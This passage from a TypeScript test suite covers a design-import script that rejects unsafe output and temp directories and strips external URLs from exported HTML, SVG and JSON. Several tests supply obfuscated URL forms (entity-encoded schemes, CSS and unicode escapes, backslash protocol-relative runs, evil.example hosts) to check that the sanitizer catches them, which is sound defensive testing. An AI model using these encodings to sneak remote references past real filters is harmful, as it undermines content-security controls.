    const out = '/repo/project/docs/ui/source/1230';
    const temp = '/tmp/opencode/work';
    expect(() => assertSafeRoots({ outRoot: '/', tempRoot: temp, root, home })).toThrow(/unsafe output root/);
    expect(() => assertSafeRoots({ outRoot: home, tempRoot: temp, root, home })).toThrow(/unsafe output root/);
    expect(() => assertSafeRoots({ outRoot: root, tempRoot: temp, root, home })).toThrow(/unsafe output root/);
    expect(() => assertSafeRoots({ outRoot: '/repo', tempRoot: temp, root, home })).toThrow(/unsafe output root/);
    expect(() => assertSafeRoots({ outRoot: '/usr', tempRoot: temp, root, home })).toThrow(/unsafe output root/);
    expect(() => assertSafeRoots({ outRoot: '/usr/local', tempRoot: temp, root, home })).toThrow(/unsafe output root/);
    expect(() => assertSafeRoots({ outRoot: '/etc/foo', tempRoot: temp, root, home })).toThrow(/unsafe output root/);
    expect(() => assertSafeRoots({ outRoot: '/home/user/out', tempRoot: temp, root, home }))
      .toThrow(/outside batch base/);
    expect(() => assertSafeRoots({ outRoot: '/repo/project/docs/ui/source', tempRoot: temp, root, home }))
      .toThrow(/outside batch base/);
    expect(() => assertSafeRoots({ outRoot: out, tempRoot: '/tmp/w', root, home }))
      .toThrow(/outside dedicated temp base/);
    expect(() => assertSafeRoots({ outRoot: out, tempRoot: home, root, home })).toThrow(/unsafe temp root/);
    expect(() => assertSafeRoots({ outRoot: out, tempRoot: '/tmp', root, home })).toThrow(/unsafe temp root/);
    expect(() => assertSafeRoots({ outRoot: out, tempRoot: '/usr', root, home })).toThrow(/unsafe temp root/);
    expect(() => assertSafeRoots({ outRoot: out, tempRoot: '/usr/local', root, home })).toThrow(/unsafe temp root/);
    expect(() => assertSafeRoots({ outRoot: out, tempRoot: '/home', root, home })).toThrow(/unsafe temp root/);
    expect(() => assertSafeRoots({ outRoot: out, tempRoot: '/home/user/out', root, home }))
      .toThrow(/outside dedicated temp base/);
    expect(() => assertSafeRoots({
      outRoot: '/tmp/opencode/out', tempRoot: '/tmp/opencode/out',
      root, home, batchBase: '/tmp/opencode',
    })).toThrow(/overlap/);
    expect(() => assertSafeRoots({
      outRoot: '/tmp/opencode/out', tempRoot: '/tmp/opencode/out/work',
      root, home, batchBase: '/tmp/opencode',
    })).toThrow(/overlap/);
    expect(assertSafeRoots({ outRoot: out, tempRoot: temp, root, home }))
      .toEqual({ outRoot: out, tempRoot: temp });
  });

  it('rejects existing and nonexistent roots under symlinked parents', () => {
    const work = mkdtempSync(join(tmpdir(), 'design-roots-test-'));
    try {
      const real = join(work, 'real');
      mkdirSync(real, { recursive: true });
      const link = join(work, 'link');
      symlinkSync(real, link);
      const out = join(work, 'out');
      expect(() => assertSafeRoots({
        outRoot: link, tempRoot: out, root: '/repo/project', home: '/home/user',
      })).toThrow(/symlink/);
      expect(() => assertSafeRoots({
        outRoot: join(link, 'nested-out'), tempRoot: out, root: '/repo/project', home: '/home/user',
      })).toThrow(/symlink/);
      expect(() => assertSafeRoots({
        outRoot: out, tempRoot: join(link, 'nested-temp'), root: '/repo/project', home: '/home/user',
      })).toThrow(/symlink/);
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  it('produces a deterministic, idempotent output tree with zero external URLs', () => {
    const script = resolve(process.cwd(), 'scripts/design-import-1230.mjs');
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    try {
      const src = join(work, 'src');
      const exportDir = join(src, 'Screen1', 'octo-mcp-html-export');
      const assetsDir = join(src, 'Screen1', 'assets');
      mkdirSync(exportDir, { recursive: true });
      mkdirSync(assetsDir, { recursive: true });
      writeFileSync(join(exportDir, 'index.html'), `<!DOCTYPE html>
<html><head>
<script src="https://cdn.example/tailwindcss/index.js"></script>
<style>
@font-face { font-family: "HarmonyOS"; src: url("http://cdn.example/fonts/HarmonyOS_Sans_SC_Medium.woff2") format("woff2"); }
@font-face { font-family: "Missing"; src: url("http://cdn.example/fonts/Missing.woff2") format("woff2"); }
</style></head><body class="m-[24px]">
<img src="assets/a.png"><img src="assets/img.png">
</body></html>`);
      writeFileSync(join(exportDir, 'arkUIDSL.json'), JSON.stringify({
        ui: {
          children: [
            { componentName: 'Image', src: 'assets/a.png' },
            { styles: { backgroundImage: 'url("https://cdn.example/pix/remote.svg")' } },
            { styles: { backgroundImage: 'url("https://cdn.example/pix/missing.png")', color: '#fff' } },
          ],
        },
      }));
      writeFileSync(join(src, 'Screen1', 'screenshot.png'), png(1, 1));
      writeFileSync(join(assetsDir, 'a.png'), png(300, 300));
      writeFileSync(join(assetsDir, 'a.svg'), svg(10, 10));
      writeFileSync(join(assetsDir, 'img.png'), svg(8, 8));
      writeFileSync(join(assetsDir, 'remote.svg'), svg(20, 20));

      const zipPath = join(work, 'fixture.zip');
      execFileSync('python3', ['-c', [
        'import os, sys, zipfile',
        'src, dst = sys.argv[1], sys.argv[2]',
        'with zipfile.ZipFile(dst, "w") as z:',
        '    for root, _, files in os.walk(src):',
        '        for name in sorted(files):',
        '            path = os.path.join(root, name)',
        '            z.write(path, os.path.relpath(path, src))',
      ].join('\n'), src, zipPath]);

      const out = join(work, 'out');
      const temp = makeTempDir('design-import-temp-', TEMP_BASE);
      const firstLog = execFileSync(process.execPath, [script, zipPath, out, temp], { encoding: 'utf8' });
      const snapshot = (dir: string, base = dir, acc: Record<string, string> = {}) => {
        for (const name of readdirSync(dir).sort()) {
          const full = join(dir, name);
          if (statSync(full).isDirectory()) snapshot(full, base, acc);
          else acc[full.slice(base.length + 1)] = readFileSync(full).toString('base64');
        }
        return acc;
      };
      const first = snapshot(out);
      const secondLog = execFileSync(process.execPath, [script, zipPath, out, temp], { encoding: 'utf8' });
      expect(snapshot(out)).toEqual(first);
      expect(secondLog).toBe(firstLog);

      const files = Object.keys(first);
      expect(files.filter((name) => name.includes('assets/') && name.endsWith('.png')))
        .toEqual([]);
      expect(files.some((name) => name.endsWith('_shared/assets/' + sharedAssetName(neutralizeSvgExternalUrls(svg(10, 10).toString('utf8')), 'svg')))).toBe(true);
      expect(files.some((name) => name.includes('assets/') && name.includes('octo-mcp'))).toBe(false);

      const html = readFileSync(join(out, 'Screen1/index.html'), 'utf8');
      const json = readFileSync(join(out, 'Screen1/arkUIDSL.json'), 'utf8');
      expect(html).not.toMatch(/https?:\/\//i);
      expect(json).not.toMatch(/https?:\/\//i);
      expect(html).not.toContain('m-[24px]');
      expect(html).not.toContain('assets/a.png');
      expect(html).toContain('../_shared/fonts/HarmonyOS_Sans_SC_Medium.woff2');
      expect(html).not.toContain('Missing.woff2');
      expect(json).toContain('../_shared/assets/');
      expect(json).toContain('#fff');
      for (const name of files.filter((n) => n.endsWith('.svg'))) {
        expect(readFileSync(join(out, name), 'utf8')).not.toMatch(/https?:\/\//i);
      }
      expect(firstLog).toContain('Remote URL dropped: Screen1:ui.children[2].styles.backgroundImage https://cdn.example/pix/missing.png');
      expect(firstLog).toContain('missing fonts=Missing.woff2');
      expect(firstLog).toContain('png kept=0');
      expect(firstLog).toContain('traced PNG hashes=1');
      expect(firstLog).toContain('dropped remote images=1');
      for (const name of files.filter((n) => n.endsWith('.svg'))) {
        expect(readFileSync(join(out, name), 'utf8')).not.toMatch(/data:image|<image\b/i);
      }
    } finally {
      rmSync(work, { recursive: true, force: true });
    }
  });

  it('rejects shared SVG assets with nested local references during import', () => {
    const script = resolve(process.cwd(), 'scripts/design-import-1230.mjs');
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      writeZip(zipPath, [
        {
          name: 'Screen1/octo-mcp-html-export/index.html',
          data: '<!DOCTYPE html><html><body><img src="assets/outer.svg"></body></html>',
        },
        {
          name: 'Screen1/octo-mcp-html-export/arkUIDSL.json',
          data: '{}',
        },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        {
          name: 'Screen1/assets/outer.svg',
          data: '<svg xmlns="http://www.w3.org/2000/svg"><image href="assets/inner.svg"/></svg>',
        },
        { name: 'Screen1/assets/inner.svg', data: svg(20, 20) },
      ]);
      const out = join(work, 'out');
      let errorOutput = '';
      try {
        execFileSync(process.execPath, [script, zipPath, out, temp], { stdio: 'pipe' });
      } catch (err) {
        const e = err as { stderr?: Buffer; stdout?: Buffer };
        errorOutput = `${e.stderr?.toString() ?? ''}\n${e.stdout?.toString() ?? ''}`;
      }
      expect(errorOutput).toMatch(/nested local reference/);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('collects and rewrites CSS-escaped and nested local asset references during import', () => {
    const script = resolve(process.cwd(), 'scripts/design-import-1230.mjs');
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      writeZip(zipPath, [
        {
          name: 'Screen1/octo-mcp-html-export/index.html',
          data: `<!DOCTYPE html><html><head><style>.a{background:url(assets\\2f a.svg)}</style></head><body><img src="./assets/sub/b.svg"></body></html>`,
        },
        {
          name: 'Screen1/octo-mcp-html-export/arkUIDSL.json',
          data: JSON.stringify({
            styles: { backgroundImage: 'image-set("assets\\2f a.svg" 1x)' },
          }),
        },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/a.svg', data: svg(20, 20) },
        { name: 'Screen1/assets/sub/b.svg', data: svg(20, 20) },
      ]);
      const out = join(work, 'out');
      execFileSync(process.execPath, [script, zipPath, out, temp], { encoding: 'utf8' });
      const html = readFileSync(join(out, 'Screen1/index.html'), 'utf8');
      const json = readFileSync(join(out, 'Screen1/arkUIDSL.json'), 'utf8');
      expect(html).not.toContain('assets\\2f');
      expect(html).not.toContain('./assets');
      expect(json).not.toContain('assets\\2f');
      expect(json).not.toContain('image-set("assets/');
      expect(html).toContain('../_shared/assets/');
      expect(json).toContain('../_shared/assets/');
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('imports and rewrites class arbitrary background-image assets during extraction', () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      const asset = svg(24, 24);
      const assetName = sharedAssetName(neutralizeSvgExternalUrls(asset.toString('utf8')), 'svg');
      writeZip(zipPath, [
        {
          name: 'Screen1/octo-mcp-html-export/index.html',
          data: `<!DOCTYPE html><html><body><div class="p-4 [background-image:url('assets/class.svg')] [background-image:image-set('assets/class.svg' 1x)]"></div></body></html>`,
        },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: '{}' },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/class.svg', data: asset },
        { name: '_shared/tailwind-play.js', data: '/* tailwind */' },
      ]);
      const out = join(work, 'out');
      execFileSync(process.execPath, [
        resolve(process.cwd(), 'scripts/design-import-1230.mjs'), zipPath, out, temp,
      ], { encoding: 'utf8' });
      const html = readFileSync(join(out, 'Screen1/index.html'), 'utf8');
      expect(html).toContain(`[background-image:url('../_shared/assets/${assetName}')]`);
      expect(html).toContain(`[background-image:image-set('../_shared/assets/${assetName}' 1x)]`);
      expect(html).not.toContain('assets/class.svg');
      expect(existsSync(join(out, '_shared/assets', assetName))).toBe(true);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('imports entity-encoded class arbitrary background-image assets', () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      const asset = svg(24, 24);
      const assetName = sharedAssetName(neutralizeSvgExternalUrls(asset.toString('utf8')), 'svg');
      writeZip(zipPath, [
        {
          name: 'Screen1/octo-mcp-html-export/index.html',
          data: `<!DOCTYPE html><html><body><div class="&#91;background-image:url(&#39;assets/encoded.svg&#39;)&#93;"></div></body></html>`,
        },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: '{}' },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/encoded.svg', data: asset },
        { name: '_shared/tailwind-play.js', data: '/* tailwind */' },
      ]);
      const out = join(work, 'out');
      execFileSync(process.execPath, [
        resolve(process.cwd(), 'scripts/design-import-1230.mjs'), zipPath, out, temp,
      ], { encoding: 'utf8' });
      const html = readFileSync(join(out, 'Screen1/index.html'), 'utf8');
      expect(html).not.toContain('assets/encoded.svg');
      expect(html).toContain(assetName);
      expect(existsSync(join(out, '_shared/assets', assetName))).toBe(true);
      const checked = verifyBatchStatic(out).results.get('Screen1')!;
      expect(checked.errors).toEqual([]);
      expect(checked.missing).toBe(0);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('vectorizes local JPEG, GIF, and WebP assets to SVG and rejects corrupt raster bytes', async () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    const jpeg = await sharp({ create: { width: 4, height: 3, channels: 4, background: { r: 200, g: 20, b: 10, alpha: 1 } } }).jpeg().toBuffer();
    const gif = await sharp({ create: { width: 3, height: 4, channels: 4, background: { r: 10, g: 200, b: 20, alpha: 1 } } }).gif().toBuffer();
    const webp = await sharp({ create: { width: 4, height: 4, channels: 4, background: { r: 10, g: 20, b: 200, alpha: 1 } } }).webp().toBuffer();
    try {
      const zipPath = join(work, 'fixture.zip');
      writeZip(zipPath, [
        {
          name: 'Screen1/octo-mcp-html-export/index.html',
          data: '<!DOCTYPE html><html><body><img src="assets/photo.jpeg"><img src="assets/anim.gif"><img src="assets/pic.webp"></body></html>',
        },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: '{}' },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/photo.jpeg', data: jpeg },
        { name: 'Screen1/assets/anim.gif', data: gif },
        { name: 'Screen1/assets/pic.webp', data: webp },
        { name: '_shared/tailwind-play.js', data: '/* tailwind */' },
      ]);
      const out = join(work, 'out');
      execFileSync(process.execPath, [
        resolve(process.cwd(), 'scripts/design-import-1230.mjs'), zipPath, out, temp,
      ], { encoding: 'utf8' });
      const html = readFileSync(join(out, 'Screen1/index.html'), 'utf8');
      const shared = readdirSync(join(out, '_shared/assets'));
      expect(shared).toHaveLength(3);
      expect(shared.every((name) => name.endsWith('.svg'))).toBe(true);
      for (const name of shared) expect(html).toContain(`../_shared/assets/${name}`);
      expect(html).not.toMatch(/assets\/(?:photo\.jpeg|anim\.gif|pic\.webp)/);
      const checked = verifyBatchStatic(out).results.get('Screen1')!;
      expect(checked.errors).toEqual([]);
      expect(checked.missing).toBe(0);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
    const badWork = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const badTemp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(badWork, 'fixture.zip');
      writeZip(zipPath, [
        {
          name: 'Screen1/octo-mcp-html-export/index.html',
          data: '<!DOCTYPE html><html><body><img src="assets/fallback.jpg"></body></html>',
        },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: '{}' },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/fallback.jpg', data: Buffer.from('not a known image signature') },
        { name: '_shared/tailwind-play.js', data: '/* tailwind */' },
      ]);
      const out = join(badWork, 'out');
      let errorOutput = '';
      try {
        execFileSync(process.execPath, [
          resolve(process.cwd(), 'scripts/design-import-1230.mjs'), zipPath, out, badTemp,
        ], { stdio: 'pipe' });
      } catch (err) {
        const e = err as { stderr?: Buffer; stdout?: Buffer };
        errorOutput = `${e.stderr?.toString() ?? ''}\n${e.stdout?.toString() ?? ''}`;
      }
      expect(errorOutput).toMatch(/cannot vectorize raster asset Screen1\/fallback\.jpg: trace failed:/);
      expect(existsSync(out)).toBe(false);
    } finally {
      rmSync(badWork, { recursive: true, force: true });
      rmSync(badTemp, { recursive: true, force: true });
    }
  });

  it('merges wrong-default-only SVG assets and synthesizes PNG nodes with TEXT into SVG', () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      const wrongSvg = '<svg xmlns="http://www.w3.org/2000/svg" width="16" height="16"><rect width="16" height="16" fill="#123456"/></svg>';
      const wrongHtml = '<div class="node-7-9"><p class="node-7-10">Trace &amp; synth</p></div>';
      const wrongCss = `.node-7-9 { position: absolute; left: 0px; top: 0px; width: 80px; height: 30px; background-color: rgba(255, 255, 255, 1); }
        .node-7-10 { position: absolute; left: 4px; top: 5px; width: 72px; height: 20px; color: rgba(10, 20, 30, 1); font-size: 12px; font-weight: 400; font-family: Arial; line-height: 20px; text-align: center; }`;
      writeZip(zipPath, [
        {
          name: 'Screen1/octo-mcp-html-export/index.html',
          data: '<!DOCTYPE html><html><body><img src="assets/7_9.png"><img src="assets/from-wrong.svg"></body></html>',
        },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: '{}' },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/7_9.png', data: png(80, 30) },
        { name: 'Screen1/wrong-default-html-export/index.html', data: wrongHtml },
        { name: 'Screen1/wrong-default-html-export/styles.css', data: wrongCss },
        { name: 'Screen1/wrong-default-html-export/assets/from-wrong.svg', data: wrongSvg },
        { name: '_shared/tailwind-play.js', data: '/* tailwind */' },
      ]);
      const out = join(work, 'out');
      execFileSync(process.execPath, [
        resolve(process.cwd(), 'scripts/design-import-1230.mjs'), zipPath, out, temp,
      ], { encoding: 'utf8' });
      const html = readFileSync(join(out, 'Screen1/index.html'), 'utf8');
      expect(html).not.toMatch(/\.png\b/i);
      expect(html).not.toMatch(/assets\/(?:7_9|from-wrong)/);
      const sharedDir = join(out, '_shared/assets');
      const shared = readdirSync(sharedDir).sort();
      expect(shared).toHaveLength(2);
      expect(shared.every((name) => name.endsWith('.svg'))).toBe(true);
      for (const name of shared) expect(html).toContain(`../_shared/assets/${name}`);
      const contents = shared.map((name) => readFileSync(join(sharedDir, name), 'utf8')).join('\n');
      expect(contents).toContain('<text ');
      expect(contents).toContain('>Trace &amp; synth</text>');
      expect(contents).toContain('#123456');
      const checked = verifyBatchStatic(out);
      expect(checked.results.get('Screen1')!.errors).toEqual([]);
      expect(checked.globalErrors).toEqual([]);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('rejects an untraceable inline raster data URI during import', () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      writeZip(zipPath, [
        {
          name: 'Screen1/octo-mcp-html-export/index.html',
          data: '<!DOCTYPE html><html><body><img src="data:image/png;base64,AAAA"></body></html>',
        },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: '{}' },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: '_shared/tailwind-play.js', data: '/* tailwind */' },
      ]);
      const out = join(work, 'out');
      let errorOutput = '';
      try {
        execFileSync(process.execPath, [
          resolve(process.cwd(), 'scripts/design-import-1230.mjs'), zipPath, out, temp,
        ], { stdio: 'pipe' });
      } catch (err) {
        const e = err as { stderr?: Buffer; stdout?: Buffer };
        errorOutput = `${e.stderr?.toString() ?? ''}\n${e.stdout?.toString() ?? ''}`;
      }
      expect(errorOutput).toMatch(/cannot vectorize inline raster data URI/);
      expect(existsSync(out)).toBe(false);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('imports entity-quoted URL attributes and rewrites them', () => {
    const work = makeTempDir('.tmp-design-import-', BATCH_BASE);
    const temp = makeTempDir('design-import-temp-', TEMP_BASE);
    try {
      const zipPath = join(work, 'fixture.zip');
      const asset = svg(24, 24);
      const assetName = sharedAssetName(neutralizeSvgExternalUrls(asset.toString('utf8')), 'svg');
      writeZip(zipPath, [
        {
          name: 'Screen1/octo-mcp-html-export/index.html',
          data: '<!DOCTYPE html><html><body><img src=&quot;assets/entity.svg&quot;></body></html>',
        },
        { name: 'Screen1/octo-mcp-html-export/arkUIDSL.json', data: '{}' },
        { name: 'Screen1/screenshot.png', data: verifyPng(10, 10) },
        { name: 'Screen1/assets/entity.svg', data: asset },
        { name: '_shared/tailwind-play.js', data: '/* tailwind */' },
      ]);
      const out = join(work, 'out');
      execFileSync(process.execPath, [
        resolve(process.cwd(), 'scripts/design-import-1230.mjs'), zipPath, out, temp,
      ], { encoding: 'utf8' });
      const html = readFileSync(join(out, 'Screen1/index.html'), 'utf8');
      expect(html).not.toContain('assets/entity.svg');
      expect(html).toContain(assetName);
      expect(existsSync(join(out, '_shared/assets', assetName))).toBe(true);
      const checked = verifyBatchStatic(out).results.get('Screen1')!;
      expect(checked.errors).toEqual([]);
      expect(checked.missing).toBe(0);
    } finally {
      rmSync(work, { recursive: true, force: true });
      rmSync(temp, { recursive: true, force: true });
    }
  });

  it('preserves self-closing tag whitespace while rewriting asset references', () => {
    const target = '../_shared/assets/111111111111.png';
    const spaced = rewriteAssetRefs('<img src="assets/a.png" />', 'a.png', target);
    const tight = rewriteAssetRefs('<img src="assets/a.png"/>', 'a.png', target);
    expect(spaced).toBe(`<img src="${target}" />`);
    expect(tight).toBe(`<img src="${target}"/>`);
  });

  it('minifies newline whitespace between tags and keeps inline text spaces', () => {
    const input = '<div>\n  <span> </span>\n  <i>x</i>\n</div>';
    expect(minifyHtmlBetweenTags(input)).toBe('<div><span> </span><i>x</i></div>');
  });

  it('finds and cleans remote URLs from JSON style values by basename', () => {
    const input: { ui: { children: { styles: Record<string, string> }[] } } = {
      ui: {
        children: [
          { styles: { backgroundImage: 'url("https://cdn.example/pix/abc.png")' } },
          { styles: { backgroundImage: 'url("https://cdn.example/pix/missing")', color: '#fff' } },
          { styles: { backgroundImage: 'url("https://cdn.example/pix/ok.svg")' } },
        ],
      },
    };
    expect(findJsonExternalUrls(input)).toEqual([
      { path: 'ui.children[0].styles.backgroundImage', url: 'https://cdn.example/pix/abc.png' },
      { path: 'ui.children[1].styles.backgroundImage', url: 'https://cdn.example/pix/missing' },
      { path: 'ui.children[2].styles.backgroundImage', url: 'https://cdn.example/pix/ok.svg' },
    ]);
    expect(findJsonExternalUrls('https://evil.example/a.png')).toEqual([
      { path: '', url: 'https://evil.example/a.png' },
    ]);
    expect(findJsonExternalUrls([{ styles: { backgroundImage: 'https://evil.example/b.png' } }], 'ui')).toEqual([
      { path: 'ui[0].styles.backgroundImage', url: 'https://evil.example/b.png' },
    ]);
    const topLevel = cleanJsonExternalUrls('https://evil.example/a.png', () => null);
    expect(topLevel.value).toBe('');
    expect(topLevel.changes).toEqual([
      { path: '', url: 'https://evil.example/a.png', action: 'dropped' },
    ]);
    const result = cleanJsonExternalUrls(input, (name) => {
      if (name === 'abc.png') return '../_shared/assets/111111111111.png';
      if (name === 'ok.svg') return '../_shared/assets/222222222222.svg';
      return null;
    });
    const cleaned = result.value as typeof input;
    expect(cleaned.ui.children[0].styles.backgroundImage).toBe('url("../_shared/assets/111111111111.png")');
    expect('backgroundImage' in cleaned.ui.children[1].styles).toBe(false);
    expect(cleaned.ui.children[1].styles.color).toBe('#fff');
    expect(cleaned.ui.children[2].styles.backgroundImage).toBe('url("../_shared/assets/222222222222.svg")');
    expect(result.changes.map((c) => [c.path, c.action])).toEqual([
      ['ui.children[0].styles.backgroundImage', 'rewritten'],
      ['ui.children[1].styles.backgroundImage', 'dropped'],
      ['ui.children[2].styles.backgroundImage', 'rewritten'],
    ]);
    expect(findJsonExternalUrls(result.value)).toEqual([]);
  });

  it('neutralizes raw SVG namespace URLs without changing the decoded URI', () => {
    const input = '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="https://www.w3.org/1999/xlink"></svg>';
    const output = neutralizeSvgExternalUrls(input);
    expect(output).toBe('<svg xmlns="&#104;ttp://www.w3.org/2000/svg" xmlns:xlink="&#104;ttps://www.w3.org/1999/xlink"></svg>');
    expect(output).not.toMatch(/https?:\/\//i);
  });

  it('strips non-namespace external references from SVG attributes and style text', () => {
    const input = `<svg xmlns="http://www.w3.org/2000/svg" xmlns:evil="https://evil.example/ns">
<image href="https://cdn.example/a.png" />
<style>@import url("//cdn.example/x.css"); .a{background:url(&#104;ttps://cdn.example/b.png)} .b{fill:red}</style>
<rect style="fill:url(//cdn.example/c.png)" width="1" height="1" />
<text>https://cdn.example/text</text></svg>`;
    const output = neutralizeSvgExternalUrls(input);
    expect(output).not.toMatch(/https?:\/\//i);
    expect(output).not.toMatch(/\/\/cdn\.example/i);
    expect(output).not.toContain('evil.example');
    expect(output).toContain('xmlns="&#104;ttp://www.w3.org/2000/svg"');
    expect(output).toContain('.b{fill:red}');
    expect(output).toContain('background:none');
    expect(findExternalUrls(output)).toEqual([]);
  });

  it('scans decoded external URLs while ignoring namespaces, data URIs, and //comments', () => {
    expect(findExternalUrls('<svg xmlns="http://www.w3.org/2000/svg"></svg>')).toEqual([]);
    expect(findExternalUrls('<img src="data:image/png;base64,aHR0cHM6Ly9leGFtcGxl">')).toEqual([]);
    expect(findExternalUrls('var x=1;//comment\nfoo();')).toEqual([]);
    expect(findExternalUrls('/* //also-comment */')).toEqual([]);
    expect(findExternalUrls('<img src="//cdn.example/pic.png">')).toEqual(['//cdn.example/pic.png']);
    expect(findExternalUrls('&#104;ttps://cdn.example/entity.png')).toEqual(['https://cdn.example/entity.png']);
    expect(findExternalUrls('url(\\2f \\2f cdn.example/bg.png)')).toEqual(['//cdn.example/bg.png']);
    expect(findExternalUrls('var u="\\u002f\\u002fcdn.example/a.png"')).toEqual(['//cdn.example/a.png']);
    expect(findExternalUrls('<img src="&#104ttps://cdn.example/x.png">'))
      .toEqual(['https://cdn.example/x.png']);
    expect(findExternalUrls('https&colon;&sol;&sol;cdn.example/x.png'))
      .toEqual(['https://cdn.example/x.png']);
    expect(findExternalUrls('https&#58;//cdn.example/x.png'))
      .toEqual(['https://cdn.example/x.png']);
    expect(verifyFindExternalUrls('url(//cdn.example/a.png)')).toEqual(['//cdn.example/a.png']);
    expect(unescapeHtml('&NotEqualTilde;')).toBe('\u2242\u0338');
    expect(unescapeHtml('&copy 2026')).toBe('\u00a9 2026');
  });

  it('normalizes and drops backslash protocol-relative JSON URLs', () => {
    for (const form of ['\\\\host/path', '\\/host/path', '\\host/path']) {
      expect(findExternalUrls(`x ${form} y`)).toEqual(['//host/path']);
      expect(verifyFindExternalUrls(`x ${form} y`)).toEqual(['//host/path']);
      expect(findJsonExternalUrls({ nested: { src: form } }))
        .toEqual([{ path: 'nested.src', url: '//host/path' }]);
      const cleaned = cleanJsonExternalUrls(
        { src: form },
        (name: string) => `../_shared/assets/${name}`,
      );
      expect(cleaned.value).toEqual({});
      expect(cleaned.changes).toEqual([
        { path: 'src', url: '//host/path', action: 'dropped' },
      ]);
    }
    expect(transformExternalUrls(
      '<img src="\\\\host/path">',
      () => '/local.png',
    )).toBe('<img src="/local.png">');
    const root = buildBatch({
      'Screen1/index.html': '<!DOCTYPE html><html><body></body></html>',
      'Screen1/arkUIDSL.json': JSON.stringify({ src: '\\\\evil.example/x' }),
      'Screen1/screenshot.png': verifyPng(10, 10),
    }, { dirs: ['_shared/assets'] });
    try {
      const errors = verifyBatchStatic(root).results.get('Screen1')!.errors.join('\n');
      expect(errors).toContain('external URL in arkUIDSL.json: //evil.example/x');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('normalizes mixed slash and backslash protocol-relative URL runs', () => {
    const forms = [
      '///host/path',
      '/////host/path',
      '//\\host/path',
      '//\\/host/path',
      '\\\\host/path',
      '\\/host/path',
      '\\host/path',
    ];
    for (const form of forms) {
      expect(findExternalUrls(`x ${form} y`)).toEqual(['//host/path']);
      expect(verifyFindExternalUrls(`x ${form} y`)).toEqual(['//host/path']);
      expect(findJsonExternalUrls({ nested: { src: form } }))
        .toEqual([{ path: 'nested.src', url: '//host/path' }]);
      const cleaned = cleanJsonExternalUrls(
        { src: form },
        (name: string) => `../_shared/assets/${name}`,
      );
      expect(cleaned.value).toEqual({});
      expect(cleaned.changes).toEqual([
        { path: 'src', url: '//host/path', action: 'dropped' },
      ]);
      expect(transformExternalUrls(`<img src="${form}">`, () => '/local.png'))
        .toBe('<img src="/local.png">');
    }
  });

  it('decodes backslash entities before normalizing protocol-relative URLs', () => {
    const forms = [
      '&#92;&#92;host/path',
      '&#x5c;&#x5c;host/path',
      '&bsol;&bsol;host/path',
      '&#92;host/path',
    ];
    for (const form of forms) {
      expect(findExternalUrls(`x ${form} y`)).toEqual(['//host/path']);
      expect(verifyFindExternalUrls(`x ${form} y`)).toEqual(['//host/path']);
      expect(findJsonExternalUrls({ nested: { src: form } }))
        .toEqual([{ path: 'nested.src', url: '//host/path' }]);
      const cleaned = cleanJsonExternalUrls(
        { src: form },
        (name: string) => `../_shared/assets/${name}`,
      );
      expect(cleaned.value).toEqual({});
      expect(cleaned.changes).toEqual([
        { path: 'src', url: '//host/path', action: 'dropped' },
      ]);
      expect(transformExternalUrls(`<img src="${form}">`, () => '/local.png'))
        .toBe('<img src="/local.png">');
    }
  });

  it('defaults to the documented v215 archive', () => {
    expect(DEFAULT_ZIP.endsWith('/Downloads/octo-1230-v215-all.zip')).toBe(true);
